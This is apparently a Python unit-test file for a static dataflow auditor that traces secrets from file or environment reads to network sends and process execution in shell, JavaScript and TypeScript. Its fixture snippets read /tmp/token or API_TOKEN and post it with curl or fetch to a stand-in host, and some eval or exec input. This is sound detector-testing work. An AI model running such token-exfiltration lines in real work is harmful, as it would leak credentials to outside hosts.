from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

import pyarrow.parquet as pq

from tests.test_graph_mg1 import create_fixture

from auditor.graph.mg1_ast import build_mg1_graph
from auditor.graph.mg1_multilang import build_mg1_multilang_graph
from auditor.graph.mg2_builder import build_mg2a_operations
from auditor.graph.mg2a_multilang_builder import build_mg2a_multilang
from auditor.graph.mg2b_builder import build_mg2b_dataflow
from auditor.graph.mg2b_multilang_builder import build_mg2b_multilang
from auditor.graph.mg2b_multilang_dataflow import (
    MultilangAnalysisBudgetExceeded,
    analyze_multilang_dataflow,
)
from auditor.graph.mg2b_multilang_validation import (
    validate_mg2b_multilang_directory,
    validate_multilang_flow_rows,
)


SOURCES = {
    ("case_py", "main.py"): "from pathlib import Path\nimport requests\nx=Path('x').read_text()\nrequests.post('https://fixture.invalid',data=x)\n",
    ("sh_direct", "run.sh"): 'secret=$(cat /tmp/token)\ncurl -d "$secret" https://fixture.invalid\n',
    ("sh_multi", "run.sh"): 'a=$(cat /tmp/token)\nb="$a"\nc="$b"\ncurl -d "$c" https://fixture.invalid\n',
    ("sh_kill", "run.sh"): 'a=$(cat /tmp/token)\na=hello\ncurl -d "$a" https://fixture.invalid\n',
    ("sh_pipe", "run.sh"): 'cat /tmp/token | curl --data-binary @- https://fixture.invalid\n',
    ("sh_pipe_bad", "run.sh"): 'cat /tmp/token | curl https://fixture.invalid\n',
    ("sh_redirect", "run.sh"): 'cat < /tmp/token > /tmp/output\n',
    ("sh_heredoc", "run.sh"): 'cat <<EOF > /tmp/output\nfixture\nEOF\n',
    ("sh_env", "run.sh"): 'token="$API_TOKEN"\ncurl -d "$token" https://fixture.invalid\n',
    ("sh_branch", "run.sh"): 'if ok; then a=$(cat /tmp/token); fi\ncurl -d "$a" https://fixture.invalid\n',
    ("sh_dynamic", "run.sh"): 'a=$(cat /tmp/token)\neval "$a"\n',
    ("sh_side_effect", "run.sh"): 'a=$(cat /tmp/token)\ntouch SHOULD_NOT_EXIST\ncurl -d "$a" https://fixture.invalid\n',
    ("js_direct", "main.js"): 'import fs from "node:fs"; const secret=fs.readFileSync("/tmp/token","utf8"); fetch("https://fixture.invalid",{method:"POST",body:secret});\n',
    ("js_multi", "main.js"): 'const a=process.env.API_TOKEN; const b=a; const c={token:b}; fetch(url,{method:"POST",body:JSON.stringify(c)});\n',
    ("js_exec", "main.js"): 'import {exec as run} from "node:child_process"; const command=process.env.COMMAND; run(command);\n',
    ("js_alias", "main.js"): 'import {readFileSync as read} from "node:fs"; const a=read("x"); fetch(url,{body:a});\n',
    ("js_shadow", "main.js"): 'const fs={readFileSync:()=>"mock"}; const a=fs.readFileSync("x"); fetch(url,{body:a});\n',
    ("js_unrelated", "main.js"): 'import fs from "node:fs"; fs.readFileSync("x"); fetch(url,{body:"hello"});\n',
    ("js_interproc", "main.js"): 'import fs from "node:fs"; function send(x){fetch(url,{body:x});} const a=fs.readFileSync("x"); send(a);\n',
    ("js_reassign", "main.js"): 'import fs from "node:fs"; let a=fs.readFileSync("x"); a="hello"; fetch(url,{body:a});\n',
    ("ts_direct", "main.ts"): 'import fs from "node:fs"; const secret:string=fs.readFileSync("x","utf8"); fetch(url,{body:secret});\n',
}


class MG2BMultilangFixture(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.temporary = tempfile.TemporaryDirectory()
        cls.root = Path(cls.temporary.name)
        cls.p1, cls.archive, cls.mg0 = create_fixture(cls.root, SOURCES)
        cls.mg1_v1 = cls.root / "mg1_v1"
        build_mg1_graph(mg0_dir=cls.mg0, p1_dir=cls.p1, archive_path=cls.archive, output_dir=cls.mg1_v1, protected_dataset_root=cls.root / "protected")
        cls.mg1_v2 = cls.root / "mg1_v2"
        build_mg1_multilang_graph(mg0_dir=cls.mg0, p1_dir=cls.p1, archive_path=cls.archive, output_dir=cls.mg1_v2, mg1_v1_dir=cls.mg1_v1, protected_dataset_root=cls.root / "protected")
        cls.mg2a_v1 = cls.root / "mg2a_v1"
        build_mg2a_operations(mg1_dir=cls.mg1_v1, p1_dir=cls.p1, archive_path=cls.archive, output_dir=cls.mg2a_v1, protected_dataset_root=cls.root / "protected")
        cls.mg2a_v2 = cls.root / "mg2a_v2"
        build_mg2a_multilang(mg1_multilang_dir=cls.mg1_v2, mg2a_v1_dir=cls.mg2a_v1, output_dir=cls.mg2a_v2, protected_dataset_root=cls.root / "protected", review_per_stratum=2)
        cls.mg2b_v1 = cls.root / "mg2b_v1"
        build_mg2b_dataflow(mg2a_dir=cls.mg2a_v1, p1_dir=cls.p1, archive_path=cls.archive, output_dir=cls.mg2b_v1, protected_dataset_root=cls.root / "protected")
        cls.operations = pq.read_table(cls.mg2a_v2 / "operations.parquet").to_pylist()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.temporary.cleanup()

    def analyze(self, case_id: str, **budgets):
        (key, source), = [(key, value) for key, value in SOURCES.items() if key[0] == case_id]
        language = "shell" if key[1].endswith(".sh") else "typescript" if key[1].endswith((".ts", ".tsx")) else "javascript"
        operations = [row for row in self.operations if row["case_id"] == case_id]
        return analyze_multilang_dataflow(case_id=case_id, relative_path=key[1], language_id=language, file_sha256="a" * 64, data=source.encode(), operations=operations, **budgets)


class ShellDataflowTests(MG2BMultilangFixture):
    def test_direct_and_multistep_propagation(self) -> None:
        direct, _ = self.analyze("sh_direct")
        multi, _ = self.analyze("sh_multi")
        self.assertTrue(direct)
        self.assertTrue(multi)
        self.assertTrue(any(len(json.loads(row["propagation_steps"])) >= 4 for row in multi))

    def test_reassignment_kills_stale_definition(self) -> None:
        self.assertEqual(self.analyze("sh_kill")[0], [])

    def test_pipeline_requires_supported_stdin_semantics(self) -> None:
        good, _ = self.analyze("sh_pipe")
        bad, _ = self.analyze("sh_pipe_bad")
        self.assertTrue(any(row["flow_kind"] == "SHELL_PIPELINE" for row in good))
        self.assertFalse(any(row["flow_kind"] == "SHELL_PIPELINE" for row in bad))

    def test_redirection_and_heredoc_false_positive_control(self) -> None:
        redirected, _ = self.analyze("sh_redirect")
        heredoc, _ = self.analyze("sh_heredoc")
        self.assertTrue(any(row["flow_kind"] == "SHELL_REDIRECTION" for row in redirected))
        self.assertFalse(any(row["source_operation_type"] == "FILE_READ" for row in heredoc))

    def test_environment_is_distinguished_from_local_variable(self) -> None:
        flows, _ = self.analyze("sh_env")
        self.assertTrue(flows)
        self.assertTrue(all(row["source_operation_type"] == "ENV_READ" for row in flows))
        self.assertEqual(len({row["source_operation_id"] for row in flows}), 1)

    def test_branch_merge_and_dynamic_execution_remain_uncertain(self) -> None:
        branch, _ = self.analyze("sh_branch")
        dynamic, _ = self.analyze("sh_dynamic")
        self.assertTrue(branch)
        self.assertTrue(all(row["flow_status"] == "POSSIBLE_BUT_UNRESOLVED" for row in branch))
        self.assertTrue(any("branch_merge" in row["limitations"] for row in branch))
        self.assertTrue(dynamic)
        self.assertTrue(all(row["flow_status"] == "POSSIBLE_BUT_UNRESOLVED" for row in dynamic))


class JavaScriptTypeScriptDataflowTests(MG2BMultilangFixture):
    def test_javascript_direct_assignment(self) -> None:
        flows, _ = self.analyze("js_direct")
        self.assertTrue(any(row["source_operation_type"] == "FILE_READ" and row["sink_operation_type"] == "NETWORK_SEND" for row in flows))

    def test_multistep_object_property_is_uncertain(self) -> None:
        flows, _ = self.analyze("js_multi")
        self.assertTrue(flows)
        self.assertTrue(all(row["flow_status"] == "POSSIBLE_BUT_UNRESOLVED" for row in flows))
        self.assertTrue(any("container_or_property_propagation" in row["limitations"] for row in flows))

    def test_process_execution_and_import_alias(self) -> None:
        execution, _ = self.analyze("js_exec")
        alias, _ = self.analyze("js_alias")
        self.assertTrue(any(row["sink_operation_type"] == "PROCESS_EXEC" for row in execution))
        self.assertTrue(any(row["source_operation_type"] == "FILE_READ" for row in alias))

    def test_shadowing_downgrades_and_unrelated_cooccurrence_has_no_flow(self) -> None:
        shadowed, _ = self.analyze("js_shadow")
        unrelated, _ = self.analyze("js_unrelated")
        self.assertTrue(shadowed)
        self.assertTrue(all(row["flow_status"] == "POSSIBLE_BUT_UNRESOLVED" for row in shadowed))
        self.assertEqual(unrelated, [])

    def test_reassignment_kills_and_interprocedural_flow_is_not_invented(self) -> None:
        self.assertEqual(self.analyze("js_reassign")[0], [])
        self.assertEqual(self.analyze("js_interproc")[0], [])

    def test_typescript_direct_flow_without_compilation(self) -> None:
        flows, _ = self.analyze("ts_direct")
        self.assertTrue(any(row["language_id"] == "typescript" for row in flows))

    def test_deterministic_ids_and_budget_exhaustion(self) -> None:
        first, _ = self.analyze("js_direct")
        second, _ = self.analyze("js_direct")
        self.assertEqual([row["flow_id"] for row in first], [row["flow_id"] for row in second])
        with self.assertRaises(MultilangAnalysisBudgetExceeded):
            self.analyze("js_direct", max_statements=1)

    def test_static_analysis_has_no_side_effects(self) -> None:
        marker = self.root / "SHOULD_NOT_EXIST"
        self.analyze("sh_side_effect")
        self.assertFalse(marker.exists())


class MG2BMultilangBuilderValidationTests(MG2BMultilangFixture):
    def build(self, name: str = "mg2b_v2") -> Path:
        output = self.root / name
        build_mg2b_multilang(
            mg1_multilang_dir=self.mg1_v2,
            mg2a_multilang_dir=self.mg2a_v2,
            mg2b_v1_dir=self.mg2b_v1,
            output_dir=output,
            protected_dataset_root=self.root / "protected",
            review_per_stratum=2,
        )
        return output

    def test_builder_artifacts_and_independent_validation(self) -> None:
        output = self.build("builder")
        report = validate_mg2b_multilang_directory(output, mg1_multilang_dir=self.mg1_v2, mg2a_multilang_dir=self.mg2a_v2)
        self.assertEqual(report["status"], "valid")
        self.assertEqual(report["cross_case_flow_count"], 0)
        self.assertEqual(report["orphan_endpoint_count"], 0)
        self.assertEqual(report["duplicate_flow_id_count"], 0)
        expected = {
            "flow_candidates.parquet", "flow_evidence.parquet", "flow_edges.parquet",
            "flow_coverage.csv", "language_flow_coverage.csv", "flow_status_distribution.csv",
            "source_sink_type_distribution.csv", "analysis_limitations.csv",
            "flow_review_queue.csv", "mg2b_v1_v2_comparison.json",
            "scientific_quality_report.md", "flow_manifest.json", "flow_validation.json",
        }
        self.assertTrue(expected.issubset({path.name for path in output.iterdir()}))

    def test_evidence_integrity_and_v1_compatibility(self) -> None:
        output = self.build("evidence")
        flows = pq.read_table(output / "flow_candidates.parquet").to_pylist()
        evidence = pq.read_table(output / "flow_evidence.parquet").to_pylist()
        self.assertEqual(len(evidence), sum(len(json.loads(row["propagation_steps"])) for row in flows))
        comparison = json.loads((output / "mg2b_v1_v2_comparison.json").read_text(encoding="utf-8"))
        self.assertTrue(comparison["language_sets_are_disjoint"])
        self.assertFalse(comparison["python_v1_modified"])

    def test_cross_case_and_orphan_endpoints_are_rejected(self) -> None:
        flows, _ = self.analyze("js_direct")
        operations = [row for row in self.operations if row["case_id"] == "js_direct"]
        bad = [dict(row) for row in flows]
        bad[0]["case_id"] = "other"
        report = validate_multilang_flow_rows(bad, [], [], operations)
        self.assertEqual(report["status"], "invalid")
        self.assertGreater(report["cross_case_flow_count"], 0)
        orphan = [dict(row) for row in flows]
        orphan[0]["source_operation_id"] = "missing"
        report = validate_multilang_flow_rows(orphan, [], [], operations)
        self.assertGreater(report["orphan_endpoint_count"], 0)

    def test_source_hash_mismatch_and_output_protection(self) -> None:
        output = self.build("tamper")
        manifest_path = self.mg2a_v2 / "operation_manifest.json"
        original = manifest_path.read_text(encoding="utf-8")
        try:
            manifest_path.write_text(original + " ", encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "source artifact|hash mismatch|output artifact"):
                validate_mg2b_multilang_directory(output, mg1_multilang_dir=self.mg1_v2, mg2a_multilang_dir=self.mg2a_v2)
        finally:
            manifest_path.write_text(original, encoding="utf-8")
        with self.assertRaises(FileExistsError):
            build_mg2b_multilang(mg1_multilang_dir=self.mg1_v2, mg2a_multilang_dir=self.mg2a_v2, mg2b_v1_dir=self.mg2b_v1, output_dir=output, protected_dataset_root=self.root / "protected")


if __name__ == "__main__":
    unittest.main()
